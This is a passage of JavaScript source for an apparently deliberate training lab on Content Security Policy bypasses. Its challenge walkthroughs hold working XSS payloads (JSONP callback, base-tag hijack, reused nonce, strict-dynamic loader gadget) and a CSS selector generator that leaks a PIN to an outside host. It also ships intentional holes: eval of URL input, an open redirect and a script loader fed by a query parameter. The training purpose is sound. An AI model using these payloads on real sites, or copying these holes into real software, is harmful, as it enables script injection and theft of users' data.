      'Inject a script tag pointing at that same-origin URL; the callback runs in the page origin and the ' +
        "challenge page's JSONP response hands back the flag.",
    ],
    payload,
    tryUrl: qLink('09', 'q', payload),
    note: 'Other common \'self\' bypasses: JSONP APIs, user-uploaded files served with a JS-ish MIME type when ' +
      '<code>X-Content-Type-Options: nosniff</code> is missing, and same-origin scripts with gadgets. ' +
      'Try <code>?callback=console.log</code> to log the response in the console as well.',
  });
  const target = echoTarget(q, '', '09');
  const body = await shell({
    cid: '09', title: "'self' + same-origin JSONP", diff: 'Easy',
    summary: "script-src 'self' allows any same-origin URL that returns JavaScript, including a JSONP API.",
    learn: "'self' trusts the entire origin: API endpoints and JSONP included.",
    policyDisplay: headerPolicy(policy),
    instHtml, targetHtml: target,
    headScripts: '<script src="/static/lab.js?c=09"></script>',
  });
  return { headers: { 'Content-Security-Policy': policy }, body };
}

async function build_10(params, url, env) {
  const q = first(params, 'q');
  const APP = url.origin;
  const CDN = cdnOrigin(url, env);
  const nonce = randomHex(16);
  const policy = "script-src 'nonce-" + nonce + "' 'strict-dynamic'; img-src 'self'; connect-src 'self'";
  const payload = '<base href="' + CDN + '/">';
  const instHtml = inst({
    why: "The policy uses a fresh random nonce plus <code>'strict-dynamic'</code>, so inline injection without the " +
      'nonce is dead. But the app has a legitimate external script at the end of the page: ' +
      '<code>&lt;script nonce="…" src="assets/app.js"&gt;&lt;/script&gt;</code> — a <b>relative URL</b> with ' +
      'a valid nonce attribute. The policy is missing <code>base-uri</code>, so a <code>&lt;base href&gt;</code> ' +
      'tag can change where relative URLs resolve. Browsers honour a <code>&lt;base&gt;</code> tag even when it ' +
      'is injected into <code>&lt;body&gt;</code>, for all elements parsed after it.',
    steps: [
      'You cannot guess the per-response nonce for your injected HTML, so try to <i>reuse</i> a nonce the page ' +
        'already has instead of forging one.',
      'Inject <code>&lt;base href="' + esc(CDN) + '/"&gt;</code> into the reflection, which sits before the ' +
        'footer script. The page\'s relative script URL <code>assets/app.js</code> now resolves to ' +
        '<code>' + esc(CDN) + '/assets/app.js</code> — an evil script on the CDN.',
      'The <code>&lt;script&gt;</code> element still carries its valid nonce attribute, so the browser\'s nonce check ' +
        'passes and it loads the CDN script regardless of origin.',
    ],
    payload,
    tryUrl: qLink('10', 'q', payload, APP),
    note: "Defense: always add <code>base-uri 'none'</code> (or <code>base-uri 'self'</code>) to your CSP. The lab's " +
      'own navigation links on this challenge are absolute so they keep working after your base tag hijacks the ' +
      'document base URL. The nonce in the displayed policy is for <i>this</i> response only — if you paste it ' +
      'into a payload and reload, the server generates a new random nonce and the injection is blocked.',
  });
  const target = (
    targetForm('q', q, 'Search query', 'Enter a value or payload…', APP + '/ch/10/') +
    outputBox('10', q ? q : '<span class="muted">(waiting for input — open Show Inst to get the payload)</span>', '?q=…') +
    '<script nonce="' + nonce + '" src="assets/app.js"></script>'
  );
  const body = await shell({
    cid: '10', title: "base-uri missing: hijack a nonce'd relative script", diff: 'Hard',
    summary: "Per-response nonce + strict-dynamic, no base-uri. A relative nonce'd script sits after your injection point.",
    learn: 'Missing base-uri lets injected <base> redirect relative script URLs; a valid nonce then authorises the hijacked URL.',
    policyDisplay: headerPolicy(policy),
    instHtml, targetHtml: target,
    headScripts: '<script src="/static/lab.js?c=10" nonce="' + nonce + '"></script>',
    linkPrefix: APP,
  });
  return { headers: { 'Content-Security-Policy': policy }, body };
}

async function build_11(params, url, env) {
  const q = first(params, 'q');
  const policy = "script-src 'nonce-" + STATIC_NONCE + "' 'strict-dynamic'; img-src 'self'; connect-src 'self'";
  const payload = '<script nonce="' + STATIC_NONCE + '">' + proveJs('11') + '</script>';
  const instHtml = inst({
    why: 'The policy looks strong: nonce + <code>\'strict-dynamic\'</code>. But the nonce value is ' +
      '<b>hardcoded and identical on every response</b> (check with the command below). A nonce only prevents ' +
      'injection if it is unpredictable and changes on every response — a reused nonce is simply a public ' +
      'constant that the attacker can put on any injected script tag.',
    steps: [
      'Inspect the CSP header, then reload (or run the curl command below). The nonce never changes.',
      'Since the nonce is known and valid for every response, inject an inline script carrying that nonce ' +
        'attribute. The browser accepts it just like the app’s own nonce’d scripts.',
    ],
    payload,
    tryUrl: qLink('11', 'q', payload),
    note: 'Quick check: <code>curl -sI ' + esc(url.origin) + '/ch/11/ | grep -i content-security-policy</code> — run it ' +
      'twice, the nonce is identical. Causes in real apps: static assets/templates with a baked-in nonce, ' +
      'cached HTML responses, or a weak/predictable nonce generator. Fix: cryptographically random nonce ' +
      '(≥128 bits) generated fresh per response, never cached. Also valid: hashes, but only if the whole script ' +
      'content is fixed.',
  });
  const target = echoTarget(q, '', '11');
  const body = await shell({
    cid: '11', title: 'Hardcoded / reused nonce', diff: 'Medium',
    summary: 'The policy has a nonce + strict-dynamic, but the nonce is the same hardcoded value in every response.',
    learn: 'A nonce reused across responses is a public constant; reuse it on your injected script.',
    policyDisplay: headerPolicy(policy),
    instHtml, targetHtml: target,
    headScripts: '<script src="/static/lab.js?c=11" nonce="' + STATIC_NONCE + '"></script>',
  });
  return { headers: { 'Content-Security-Policy': policy }, body };
}

async function build_12(params, url, env) {
  const q = first(params, 'q');
  const widget = first(params, 'widget');
  const CDN = cdnOrigin(url, env);
  const nonce = randomHex(16);
  const policy = "script-src 'nonce-" + nonce + "' 'strict-dynamic'; img-src 'self'; connect-src 'self'";
  const attackWidget = CDN + '/evil.js?c=12';
  const instHtml = inst({
    why: "There is <b>no host allowlist at all</b> — only a nonce + <code>'strict-dynamic'</code>. That blocks inline " +
      "injection and ignores host-source rules, so classic payloads fail. <code>'strict-dynamic'</code> trusts " +
      'scripts that are created by an already-trusted script (a nonce\'d script). The page includes a trusted ' +
      '“widget loader” script carrying the valid nonce. That loader reads <code>?widget=&lt;url&gt;</code> and ' +
      'creates a <code>&lt;script&gt;</code> element pointing at whatever URL you supply. Because the creation ' +
      "happens inside a nonce'd trusted script, <code>'strict-dynamic'</code> lets the new script load from " +
      '<i>any</i> origin — including the CDN.',
    steps: [
      'Confirm that straightforward HTML injection is dead: an inline <code>&lt;script&gt;alert(1)&lt;/script&gt;</code> ' +
        'in the search box is blocked because it has no valid nonce (and you cannot predict the per-response nonce).',
      'Read the trusted scripts on the page. The widget loader is nonce’d and turns the <code>widget</code> query ' +
        'parameter into a script tag — a classic trusted-loader gadget.',
      'Point it at attacker JavaScript on the CDN: <code>?widget=' + esc(attackWidget) + '</code>.',
    ],
    payload: '?widget=' + attackWidget,
    payloadLabel: 'Payload: set the widget query parameter',
    tryUrl: qLink('12', 'widget', attackWidget),
    tryLabel: 'Run widget payload',
    extra: '<div class="payload-head"><span>What fails (inline HTML injection, no nonce)</span>' +
      '<a class="btn" href="' + esc(qLink('12', 'q', '<script>alert(1)</script>')) + '">Try inline XSS (blocked ❌)</a>' +
      '</div>' + codeBlock('<script>alert(1)</script>'),
    note: 'Lesson: under strict-dynamic, stop looking for weak host allowlists. Find a nonce\'d/hash\'d script that ' +
      'creates scripts, injects HTML that runs scripts, or evaluates attacker data (DOM XSS gadgets, loaders, ' +
      'third-party widget bootstraps). The trust flows from the nonce\'d script. Also: never let a trusted loader ' +
      'accept a script URL from a query parameter.',
  });
  const target = (
    '<p class="hint">Search reflects <code>q</code> raw into HTML. The trusted widget loader below reads ' +
    '<code>?widget=&lt;url&gt;</code> and injects it as a script.</p>' +
    targetForm('q', q, 'Search query') +
    outputBox('12', q ? q : '<span class="muted">(waiting for input — open Show Inst for the payload)</span>', '?q=…') +
    '<div id="widget-host" class="hint">' +
      (widget ? 'Trusted widget loader requested: ' + esc(widget) : 'No widget requested.') +
    '</div>' +
    '<script nonce="' + nonce + '" src="/ch/12/widget.js"></script>'
  );
  const body = await shell({
    cid: '12', title: 'strict-dynamic gadget', diff: 'Hard',
    summary: 'Nonce + strict-dynamic only, no host allowlist. A trusted loader turns ?widget= into a <script> element.',
    learn: 'strict-dynamic trusts scripts created by trusted scripts — find a trusted gadget that creates scripts or runs data.',
    policyDisplay: headerPolicy(policy),
    instHtml, targetHtml: target,
    headScripts: '<script src="/static/lab.js?c=12" nonce="' + nonce + '"></script>',
  });
  return { headers: { 'Content-Security-Policy': policy }, body };
}

function cssRoundPayload(prefix, cdn) {
  const rules = [];
  for (const d of '0123456789') {
    const cand = prefix + d;
    rules.push('#pin[value^="' + cand + '"]{background-image:url("' + cdn + '/leak?d=' + cand + '")}');
  }
  return '<style>\n' + rules.join('\n') + '\n</style>';
}

async function build_13(params, url, env) {
  const q = first(params, 'q');
  const CDN = cdnOrigin(url, env);
  const policy = "default-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' " + CDN + "; connect-src 'self'";
  const round1 = cssRoundPayload('', CDN);
  const genSnippet = [
    "prefix => '<style>' + [...'0123456789'].map(d => {",
    '  const p = prefix + d;',
    `  return \`#pin[value^="\${p}"]{background-image:url("${CDN}/leak?d=\${p}")}\`;`,
    "}).join('') + '</style>'",
  ].join('\n');
  const instHtml = inst({
    why: 'No JavaScript needed. The app reflects your input raw into HTML and the policy allows inline CSS ' +
      "(<code>style-src 'unsafe-inline'</code>) plus images from the CDN. CSS attribute selectors can ask yes/no " +
      'questions about the DOM and conditionally fetch a URL: <code>#pin[value^="4"]</code> matches only when ' +
      'the <code>value</code> attribute of the PIN input starts with <code>4</code>. If the rule matches, the ' +
      'browser requests the <code>background-image</code> URL — a blind oracle that leaks one digit at a time.',
    steps: [
      'Open the leak log in a second tab. Every <code>/leak</code> request that reaches the CDN (redirected to the app log) is recorded there.',
      'Submit the round-1 payload: 10 rules guess the first digit (0–9) of <code>#pin</code>\'s <code>value</code> ' +
        'attribute. Only the matching rule fires, so exactly one <code>/leak?d=&lt;digit&gt;</code> request appears.',
      'Read the leaked <code>d</code> value — that is the first digit. Use the generator snippet below with that ' +
        'prefix to build the next round (rules for <code>40</code>…<code>49</code>), submit it, and see which one hits.',
      'Repeat for each digit. When your prefix reaches all 4 digits and leaks the full PIN, the flag is ' +
        'revealed on the <a href="/leaks">leak log</a> for your session — read it there and submit the flag to mark the challenge solved.',
    ],
    payload: round1,
    payloadLabel: 'Round 1 payload (guesses the first digit 0–9)',
    tryUrl: qLink('13', 'q', round1),
    tryLabel: 'Run round 1 payload',
    note: 'Iterate: leaked <code>d=4</code> → set prefix <code>4</code> → next leak <code>d=48</code> → prefix ' +
      '<code>48</code> → … until the full 4-digit PIN leaks. This is blind exfiltration: the CSS never reads data ' +
      'directly, it only turns guesses into conditional network requests. Real targets use the same idea to ' +
      'steal CSRF tokens, API keys or PII stored in input values/attributes; it works when HTML injection exists, ' +
      'inline styles are allowed, and <code>img-src</code> permits an attacker-reachable origin. ' +
      '<code>style-src</code> restrictions and Trusted Types help prevent the injection in the first place.',
    extra: '<div class="payload-head"><span>Open the log / generator for next rounds</span>' +
      '<a class="btn" href="/leaks" target="_blank" rel="noopener">Open leak log</a></div>' + codeBlock(genSnippet),
  });
  const target = (
    '<div class="profile-card">' +
    '<div class="avatar">A</div>' +
    '<div><strong>Abdelrahim</strong>' +
    '<div class="muted">Account PIN (secret, stored in the value attribute — read it with CSS, not your eyes):</div>' +
    '<input id="pin" class="secret-pin" type="text" value="' + PIN + '" readonly aria-label="secret pin">' +
    '</div></div>' +
    targetForm('q', q, 'Theme CSS / HTML (reflected raw into the page)') +
    outputBox('13', '<span class="out-label">Result</span> ' +
      (q ? q : '<span class="muted">(waiting for input — open Show Inst for round 1)</span>'), '?q=…')
  );
  const body = await shell({
    cid: '13', title: 'Blind CSS exfiltration', diff: 'Hard',
    summary: 'No JavaScript needed. Inject CSS attribute-selector rules that leak the secret PIN one digit at a time via CDN requests.',
    learn: 'If you can inject HTML and inline CSS is allowed, CSS selectors + background-image can exfiltrate DOM attributes blindly.',
    policyDisplay: headerPolicy(policy),
    instHtml, targetHtml: target,
    headScripts: '<script src="/static/lab.js?c=13"></script>',
  });
  return { headers: { 'Content-Security-Policy': policy }, body };
}

const BUILDERS = {
  '01': build_01, '02': build_02, '03': build_03, '04': build_04,
  '05': build_05, '06': build_06, '07': build_07, '08': build_08,
  '09': build_09, '10': build_10, '11': build_11, '12': build_12,
  '13': build_13,
};

// ---------------------------------------------------------------------------
// Dashboard and leak log
// ---------------------------------------------------------------------------

async function buildDashboard(APP, CDN) {
  const s = await getState();
  const cards = CHALLENGES.map((ch) => {
    const solved = !!s.solved[ch.id];
    const stCls = solved ? 'ch-status solved' : 'ch-status';
    const stTxt = solved ? 'SOLVED ✅' : 'Open →';
    return (
      '<a class="ch-card" href="/ch/' + ch.id + '/">' +
      '<div class="top"><span class="num">Challenge ' + ch.id + '</span>' +
      '<span class="badge diff-' + ch.diff.toLowerCase() + '">' + esc(ch.diff) + '</span></div>' +
      '<div class="title">' + esc(ch.title) + '</div>' +
      '<div class="desc">' + esc(ch.summary) + '</div>' +
      '<div class="top"><span class="muted">/ch/' + ch.id + '/</span>' +
      '<span class="' + stCls + '" data-badge="' + ch.id + '">' + stTxt + '</span></div>' +
      '</a>'
    );
  }).join('\n');

  const readCsp = [
    'Is it enforced? <code>Content-Security-Policy-Report-Only</code> never blocks. A <code>&lt;meta&gt;</code> policy only covers content parsed after the tag.',
    'Which directive controls scripts? <code>script-src-elem</code> &gt; <code>script-src</code> &gt; <code>default-src</code>.',
    "<code>'unsafe-inline'</code> without a nonce/hash/strict-dynamic? Fire inline XSS and you are done.",
    "<code>'unsafe-eval'</code>? Any eval()/Function()/setTimeout(string) sink becomes JS execution.",
    'Host allowlist? Grep every allowed origin for JSONP, Angular/JS libraries, open redirects and user-upload paths.',
    '<code>data:</code> in script-src? Load <code>&lt;script src="data:text/javascript,…"&gt;</code>.',
    '<code>nonce-…</code>? Check if it is reused/predictable; check if <code>base-uri</code> is missing; check for nonce\'d loader gadgets.',
    "<code>'strict-dynamic'</code>? Host allowlist is ignored; you need inline XSS to reuse a nonce, a trusted gadget that creates scripts, or missing <code>base-uri</code>.",
    'No JS execution needed if inline CSS is allowed and sensitive data sits in attributes — try blind CSS exfiltration.',
  ];
  const traps = [
    '<b>Report-Only ≠ enforcing.</b> It only sends reports.',
    "<b>'unsafe-inline' is silently ignored</b> when a nonce, hash or 'strict-dynamic' is present.",
    '<b>Meta CSP ordering:</b> it only applies to content parsed after the tag, and cannot set frame-ancestors, sandbox or report-uri.',
    '<b>Multiple CSP headers/policies intersect:</b> every policy must allow a resource. A weaker second policy does not loosen the first.',
    "<b>'strict-dynamic' ignores host allowlists and 'self'</b> for parser-inserted scripts; trust flows from nonce'd/hash'd scripts.",
    '<b>Allowlisted hosts are still attack surface:</b> JSONP, Angular/JS frameworks, open redirects, user uploads.',
    '<b>Path allowlists + redirects:</b> CSP skips path matching after an HTTP redirect (same origin can still match).',
    '<b>A reused/hardcoded nonce is a public constant</b>, not a secret.',
    '<b>Missing base-uri + relative nonce\'d script:</b> inject &lt;base&gt; to hijack where the script loads from.',
    "<b>style-src 'unsafe-inline' + sensitive DOM attributes:</b> blind CSS exfiltration leaks data without any script.",
  ];
  const tools = [
    '<a href="https://csp-evaluator.withgoogle.com/" target="_blank" rel="noopener">Google CSP Evaluator</a> — paste a policy, it flags unsafe-inline, missing base-uri, weak allowlists and more.',
    '<a href="https://github.com/swisskyrepo/PayloadsAllTheThings" target="_blank" rel="noopener">PayloadsAllTheThings</a> — CSP Bypass section with JSONP endpoints and payload lists.',
    '<a href="https://book.hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html" target="_blank" rel="noopener">HackTricks — CSP bypass</a> — decision tree and techniques.',
    'Browser DevTools Console — every blocked load prints the violated directive and blocked URI.',
  ];

  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>CSP Bypass Lab</title>
<link rel="stylesheet" href="/static/lab.css">
</head>
<body>
<header class="topbar">
  <a class="brand" href="/">🧪 401 EG | CSP BYPASS LAB</a>
  <div class="meta">
    <span class="badge">13 challenges</span>
    <a class="btn" href="/leaks">Leak log</a>
    <a class="btn ghost" href="/api/reset">Reset progress</a>
  </div>
</header>
<main class="wrap">
  <section class="hero">
    <h1>CSP Bypass Lab</h1>
    <p>13 hands-on challenges taking you from <code>Report-Only</code> and <code>'unsafe-inline'</code> to
    <code>strict-dynamic</code> gadgets, nonce pitfalls, <code>base-uri</code> hijacking and blind CSS exfiltration.
    Every challenge shows the exact policy it enforces, a vulnerable mini-app, and a <b>Show Inst</b> panel with the full walkthrough.</p>
    <p>The lab imitates a production app on <code>${esc(APP)}</code> plus one allowlisted third-party
    CDN on <code>${esc(CDN)}</code>. Everything is intentionally vulnerable — for training only.</p>
    <div class="tags">
      <span class="badge">Report-Only</span><span class="badge">unsafe-inline / unsafe-eval</span>
      <span class="badge">meta CSP</span><span class="badge">data: URIs</span><span class="badge">JSONP</span>
      <span class="badge">Angular CSTI</span><span class="badge">path allowlist + open redirect</span>
      <span class="badge">nonce reuse</span><span class="badge">strict-dynamic gadgets</span>
      <span class="badge">base-uri</span><span class="badge">CSS exfil</span>
    </div>
  </section>

  <section class="card">
    <h2>How the lab works</h2>
    <ul class="kbd-list">
      <li>Open a challenge, then either type/paste a payload into the target app's form or click the
      <b>Run this payload</b> button inside <b>Show Inst</b>.</li>
      <li>Flags live only on the server — never in page source, never in a cookie. JS exploit payloads must
      prove in-page execution to <code>/api/prove</code> with the session canary the lab UI fetches on page load
      (<code>document.documentElement.dataset.labCanary</code>); only then does the server release the flag to
      your payload. JSONP challenges hand the flag to the callback that runs on the challenge page. In a real
      target you would use <code>alert(document.domain)</code>, cookie theft, etc.</li>
      <li>On success your payload alerts the flag. Paste it into <b>Capture the flag</b> to mark the challenge
      <b>SOLVED ✅</b>. <b>Show Inst</b> stays locked until the flag is submitted. Use
      <a href="/api/reset">Reset progress</a> to start over.</li>
      <li>Challenge 13 is blind CSS exfiltration: leaking the full 4-digit secret PIN to the CDN sets the flag
      cookie. Sneak a look at the <a href="/leaks">leak log</a> while you iterate, then submit the flag.</li>
      <li>Keep DevTools open on the Console tab while testing — blocked loads show the exact CSP directive that refused them.</li>
    </ul>
  </section>

  <section class="card">
    <h2>Read a CSP in 60 seconds</h2>
    ${ol(readCsp)}
    <div class="note">Multi-word reminder: a directive can look strict and still lose because of <b>ordering</b> (meta),
    <b>bad values</b> (unsafe-inline/eval/data:), <b>trusted hosts</b> (JSONP/libs), <b>trusted scripts</b> (strict-dynamic gadgets)
    or <b>missing directives</b> (base-uri, img/connect exfil channels).</div>
  </section>

  <div class="cols">
    <section class="card">
      <h2>Common traps</h2>
      ${ul(traps)}
    </section>

    <section class="card">
      <h2>Directive cheat sheet</h2>
      <table>
        <tr><th>Directive</th><th>What you need to know</th></tr>
        <tr><td><code>default-src</code></td><td>Fallback for most directives. If <code>script-src</code> is absent, this controls scripts.</td></tr>
        <tr><td><code>script-src</code></td><td>Allowed script sources. <code>script-src-elem</code> / <code>script-src-attr</code> can override it.</td></tr>
        <tr><td><code>'unsafe-inline'</code></td><td>Allows inline scripts/handlers — ignored if a nonce, hash or 'strict-dynamic' is present.</td></tr>
        <tr><td><code>'unsafe-eval'</code></td><td>Allows eval(), Function(), string timers.</td></tr>
        <tr><td><code>'nonce-…'</code> / <code>'sha256-…'</code></td><td>Whitelists one script. Nonce must be random and fresh per response.</td></tr>
        <tr><td><code>'strict-dynamic'</code></td><td>Trusts scripts created by already-trusted scripts; host allowlists ignored in CSP3 browsers.</td></tr>
        <tr><td><code>base-uri</code></td><td>Restricts &lt;base href&gt;. Missing ⇒ relative URLs hijackable.</td></tr>
        <tr><td><code>style-src</code></td><td>CSS sources; 'unsafe-inline' permits injected &lt;style&gt; (CSS exfil).</td></tr>
        <tr><td><code>img-src</code> / <code>connect-src</code></td><td>Exfiltration channels (beacons, images, fetch).</td></tr>
      </table>
    </section>
  </div>

  <h2>Challenges</h2>
  <div class="grid">
    ${cards}
  </div>

  <section class="card" style="margin-top:16px">
    <h2>Useful tools</h2>
    ${ul(tools)}
    K1nd R3gards Hack3rs
  </section>

  <p class="footer-note">Abdelrahim@401-EG  · app ${esc(APP)} · fake CDN ${esc(CDN)} · <a href="/api/reset">Reset progress</a></p>
</main>
<script src="/static/lab.js"></script>
</body>
</html>`;
}

async function buildLeaksPage(CDN, request) {
  const s = await getState();
  const sid = request ? sidFromRequest(request) : '';
  const entries = s.leaks.slice().reverse();
  const rows = entries.map((e) => {
    const d = e.d;
    const verdict = d === PIN ? '<span class="ch-status solved">FULL PIN LEAKED ✅</span>' : '<span class="muted">prefix guess</span>';
    const when = new Date((e.time || 0) * 1000).toISOString().slice(11, 19);
    return '<tr><td class="nowrap">' + esc(when) + '</td><td>' + esc(e.query || '') + '</td><td>' + verdict + '</td></tr>';
  });
  const flagNote = sid && s.proven[sid + ':13'] && entries.some((e) => e.d === PIN)
    ? '<div class="note">🏁 Full PIN leaked! Challenge 13 flag: <code>' + esc(FLAGS['13']) +
      '</code> — paste it into the <b>Capture the flag</b> card on Challenge 13 to mark it solved.</div>'
    : '';
  const rowsHtml = rows.length
    ? rows.join('\n')
    : '<tr><td colspan="3" class="muted">No leaks yet. Run the round 1 CSS payload on Challenge 13, then come back (this page refreshes automatically).</td></tr>';
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta http-equiv="refresh" content="2">
<title>CSP Lab · Leak log</title>
<link rel="stylesheet" href="/static/lab.css">
</head>
<body>
<header class="topbar">
  <a class="brand" href="/">🧪 401 EG | CSP BYPASS LAB</a>
  <div class="meta"><span class="badge">CDN request log</span><a class="btn" href="/ch/13/">Back to Challenge 13</a></div>
</header>
<main class="wrap">
  <section class="card">
    <h1>Leak log (CDN origin)</h1>
    <p class="lede">Every request that reaches <code>${esc(CDN)}/leak</code> is listed here. This page refreshes every 2 seconds.</p>
    <div class="note">On Challenge 13, each round's CSS matches only the correct prefix and triggers one background-image request.
    Read the leaked <code>d=…</code> value, use it as the prefix for the next round, and repeat until the full 4-digit PIN leaks.</div>
    ${flagNote}
    <table class="leaks-table" style="margin-top:14px">
      <tr><th>Time</th><th>Request query</th><th>Result</th></tr>
      ${rowsHtml}
    </table>
  </section>
</main>
</body>
</html>`;
}

// ---------------------------------------------------------------------------
// JavaScript assets served by the app origin
// ---------------------------------------------------------------------------

const CH04_APP_JS = String.raw`window.addEventListener('DOMContentLoaded', function () {
  var out = document.getElementById('calc-out');
  if (!out) return;
  var code = new URLSearchParams(location.search).get('code');
  if (!code) return;
  try {
    var r = eval(code);
    out.textContent = (r === undefined) ? 'undefined' : String(r);
  } catch (err) {
    out.textContent = '\u26a0\ufe0f ' + err.message;
  }
});
`;

const CH10_BENIGN_APP_JS = "console.log('ch10: legitimate relative footer script loaded from same origin');\n";

const CH12_WIDGET_JS = String.raw`(function () {
  var host = document.getElementById('widget-host');
  var src = null;
  try { src = new URLSearchParams(location.search).get('widget'); } catch (e) {}
  if (!src) return;
  if (host) host.textContent = 'Trusted widget loader requested: ' + src;
  var s = document.createElement('script');
  s.src = src;
  document.body.appendChild(s);
})();
`;

// ---------------------------------------------------------------------------
// Responses and routing
// ---------------------------------------------------------------------------

function baseHeaders(extra) {
  return Object.assign({
    'Cache-Control': 'no-store',
    'X-Content-Type-Options': 'nosniff',
  }, extra || {});
}

function htmlResponse(html, status = 200, extraHeaders = {}) {
  return new Response(html, {
    status,
    headers: baseHeaders(Object.assign({ 'Content-Type': 'text/html; charset=utf-8' }, extraHeaders || {})),
  });
}

function jsResponse(body, status = 200, extraHeaders = {}) {
  return new Response(body, {
    status,
    headers: baseHeaders(Object.assign({ 'Content-Type': 'application/javascript; charset=utf-8' }, extraHeaders || {})),
  });
}

function jsonResponse(obj, status = 200) {
  return new Response(JSON.stringify(obj), {
    status,
    headers: baseHeaders({ 'Content-Type': 'application/json; charset=utf-8' }),
  });
}

function gifResponse() {
  return new Response(GIF, {
    status: 200,
    headers: baseHeaders({ 'Content-Type': 'image/gif' }),
  });
}

function redirectResponse(location, status = 302) {
  return new Response(null, {
    status,
    headers: { Location: location, 'Cache-Control': 'no-store' },
  });
}

function refererPath(request) {
  const ref = request.headers.get('Referer');
  if (!ref) return '';
  try { return new URL(ref).pathname; } catch (e) { return ''; }
}

function jsonpJsResponse(cb, payload, flag, cid) {
  // No cookie is ever set: the flag reaches the player only as the JSONP callback
  // argument when the payload script executes on the challenge page.
  return cb + '(' + JSON.stringify(payload) + ');\n';
}

function noContent() {
  return new Response(null, { status: 204 });
}

function notFound() {
  return htmlResponse(
    '<!doctype html><meta charset=utf-8><title>404</title>' +
    "<body style='font-family:sans-serif;padding:2rem'>" +
    "<h1>404</h1><p>Nothing here. <a href='/'>Back to CSP Lab</a></p></body>",
    404
  );
}

async function serveAsset(request, env, assetPath, contentType) {
  if (!env || !env.ASSETS) return null;
  try {
    const u = new URL(request.url);
    u.pathname = assetPath;
    u.search = '';
    const res = await env.ASSETS.fetch(new Request(u.toString(), { method: 'GET' }));
    if (!res.ok) return null;
    const buf = await res.arrayBuffer();
    return new Response(buf, {
      status: 200,
      headers: baseHeaders({ 'Content-Type': contentType }),
    });
  } catch (e) {
    return null;
  }
}

async function route(request, env, url) {
  const path = url.pathname;
  const params = url.searchParams;
  const rawQuery = url.search.slice(1);
  const APP = url.origin;
  const CDN = cdnOrigin(url, env);

  // Dashboard + lab assets
  if (path === '/' || path === '/index.html') {
    return htmlResponse(await buildDashboard(APP, CDN));
  }
  if (path === '/static/lab.css') {
    const res = await serveAsset(request, env, '/static/lab.css', 'text/css; charset=utf-8');
    return res || notFound();
  }
  if (path === '/static/lab.js' || path === '/trusted/lab.js') {
    const res = await serveAsset(request, env, '/static/lab.js', 'application/javascript; charset=utf-8');
    return res || notFound();
  }
  if (path === '/favicon.ico') {
    return noContent();
  }

  // API
  if (path === '/api/status') {
    const s = await getState();
    return jsonResponse({ solved: s.solved });
  }
  if (path === '/api/check') {
    const cid = first(params, 'c');
    const flag = first(params, 'flag').trim();
    const correct = Object.prototype.hasOwnProperty.call(FLAGS, cid) && flag === FLAGS[cid];
    if (correct) await markSolved(cid);
    return jsonResponse({ correct });
  }
  if (path === '/api/prove') {
    if (request.method !== 'POST') {
      return new Response(JSON.stringify({ error: 'POST required' }), {
        status: 405,
        headers: baseHeaders({ Allow: 'POST', 'Content-Type': 'application/json; charset=utf-8' }),
      });
    }
    const ct = (request.headers.get('Content-Type') || '').split(';', 1)[0].trim().toLowerCase();
    let body = null;
    try { body = await request.json(); } catch (e) {}
    const cid = body && typeof body.c === 'string' ? body.c : '';
    const token = body && typeof body.t === 'string' ? body.t : '';
    const sid = sidFromRequest(request);
    const s = await getState();
    const expected = sid ? (s.canaries[sid + ':' + cid] || '') : '';
    const valid = ct === 'application/json' &&
      PROVE_CIDS.has(cid) &&
      !!sid && token && token === expected &&
      refererPath(request) === '/ch/' + cid + '/';
    if (!valid) {
      return jsonResponse({ error: "prove requires a POST with this session's canary from the matching challenge page" }, 403);
    }
    s.proven[sid + ':' + cid] = true;
    await persistState();
    return jsonResponse({ flag: FLAGS[cid] });
  }
  if (path === '/api/canary') {
    const cid = first(params, 'c');
    const sid = sidFromRequest(request);
    if (!sid || !Object.prototype.hasOwnProperty.call(FLAGS, cid) || refererPath(request) !== '/ch/' + cid + '/') {
      return jsonResponse({ error: 'canary requires the matching challenge page' }, 403);
    }
    return jsonResponse({ t: await canaryFor(sid, cid) });
  }
  if (path === '/api/leak') {
    const d = first(params, 'd');
    await addLeak({ time: Date.now() / 1000, query: rawQuery, d });
    if (d === PIN) {
      const sid = sidFromRequest(request);
      if (sid) {
        const s = await getState();
        s.proven[sid + ':13'] = true;
        await persistState();
      }
    }
    return new Response(GIF, { status: 200, headers: baseHeaders({ 'Content-Type': 'image/gif' }) });
  }
  if (path === '/api/reset') {
    await resetState();
    return redirectResponse('/');
  }
  if (path === '/api/jsonp') {
    const cb = first(params, 'callback');
    if (!JSONP_CALLBACK_RE.test(cb)) {
      return jsResponse('/* callback must be a simple JS identifier */', 400);
    }
    const ref = refererPath(request);
    const jsonpCid = ref === '/ch/08/' ? '08' : ref === '/ch/09/' ? '09' : null;
    if (jsonpCid && sidFromRequest(request)) {
      const flag = FLAGS[jsonpCid];
      return jsResponse(jsonpJsResponse(cb, flag, flag, jsonpCid));
    }
    const payload = {
      endpoint: '/api/jsonp',
      ok: true,
      hint: 'same-origin JSONP callback executed in the page origin',
    };
    return jsResponse(jsonpJsResponse(cb, payload));
  }
  if (path === '/leaks') {
    return htmlResponse(await buildLeaksPage(CDN, request));
  }

  // Deliberately vulnerable open redirect used by Challenge 08
  if (path === '/trusted/go') {
    const to = first(params, 'to');
    if (to) return redirectResponse(to);
    return htmlResponse('missing ?to= target', 400);
  }

  // Challenge-specific JS assets
  if (path === '/ch/04/app.js') {
    return jsResponse(CH04_APP_JS);
  }
  if (path === '/ch/10/assets/app.js') {
    return jsResponse(CH10_BENIGN_APP_JS);
  }
  if (path === '/ch/12/widget.js') {
    return jsResponse(CH12_WIDGET_JS);
  }

  // Challenge pages
  let m = path.match(/^\/ch\/(\d\d)$/);
  if (m && Object.prototype.hasOwnProperty.call(BUILDERS, m[1])) {
    return redirectResponse('/ch/' + m[1] + '/' + (rawQuery ? '?' + rawQuery : ''));
  }
  m = path.match(/^\/ch\/(\d\d)\/$/);
  if (m && Object.prototype.hasOwnProperty.call(BUILDERS, m[1])) {
    const cid = m[1];
    const out = await BUILDERS[cid](params, url, env);
    const headers = Object.assign({}, out.headers, {
      'Referrer-Policy': 'unsafe-url',
    });
    if (!sidFromRequest(request)) {
      const arr = new Uint8Array(16);
      crypto.getRandomValues(arr);
      const sid = Array.from(arr, (b) => b.toString(16).padStart(2, '0')).join('');
